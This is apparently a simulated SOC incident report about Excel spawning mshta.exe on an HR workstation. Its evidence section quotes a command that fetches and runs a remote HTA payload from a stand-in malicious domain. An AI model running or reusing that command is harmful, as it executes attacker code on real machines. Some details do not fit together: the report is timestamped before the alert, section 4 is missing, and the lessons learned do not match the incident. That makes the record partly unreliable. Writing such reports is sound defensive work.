# Incident Report: IR-2026-003 — Suspicious Excel-to-mshta Phishing Execution on HR Workstation

| Field | Value |
| --- | --- |
| **Incident ID** | `IR-2026-003` |
| **Severity** | **HIGH** |
| **Status** | Contained (Simulated Lab Exercise) |
| **Affected Host(s)** | `WKSTN-HR-03` |
| **Affected Account(s)** | `CORP\meera.kulkarni` |
| **MITRE ATT&CK Techniques** | `T1566.001` |
| **Tactics Observed** | Initial Access |
| **Alert Count** | 1 correlated alerts |
| **Report Generated** | 2026-12-25 06:53 UTC |

## 1. Executive Summary
During routine SIEM monitoring, **1 correlated detection(s)** fired involving WKSTN-HR-03. Activity aligned with MITRE ATT&CK tactics (Initial Access) and was classified as **HIGH** severity based on alert correlation and threat intelligence enrichment.

## 2. Attack Timeline
| Timestamp (UTC) | Alert ID | Rule / MITRE | Severity | Summary |
| --- | --- | --- | --- | --- |
| `2026-12-25T10:04:11Z` | `ALERT-006` | `SOC-T1566.001` (`T1566.001`) | **HIGH** | C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE spawned C:\Windows\System32\mshta.exe under user CORP\meera.kulkarni, strongly indicating a weaponized phishing attachment or macro. |

## 3. Evidence & Indicators of Compromise (IOCs)
| Type | Indicator | Threat Intel Verdict |
| --- | --- | --- |
| `ip` | `192.0.2.77` | malicious (score 88/100) |
| `domain` | `invoice-secure-portal.example` | malicious (score 89/100) |

### Key Technical Evidence
- **`ALERT-006` (Office App Spawned mshta.exe on WKSTN-HR-03):**
  - `Parent: C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE`
  - `Image: C:\Windows\System32\mshta.exe`
  - `CommandLine: mshta.exe http://invoice-secure-portal.example/doc.hta`

## 5. Containment, Eradication & Recovery
- [ ] Isolate endpoint WKSTN-HR-03 via EDR.
- [ ] Locate the originating email/attachment and purge across all mailboxes.
- [ ] Block any associated C2 domains or IP addresses at DNS/proxy.

## 6. Lessons Learned & Detection Tuning
- Verify benign baselines (e.g., Intune `IntuneWindowsAgent.exe` and Defender `MsMpEng.exe`) remain excluded by full signed path to prevent alert fatigue.
- Add automated SOAR blocking rules for high-confidence external brute-force IPs (>5 failures + threat intel match).
- Ensure MFA and passwordless/key-based SSH access are enforced across all exposed hosts.
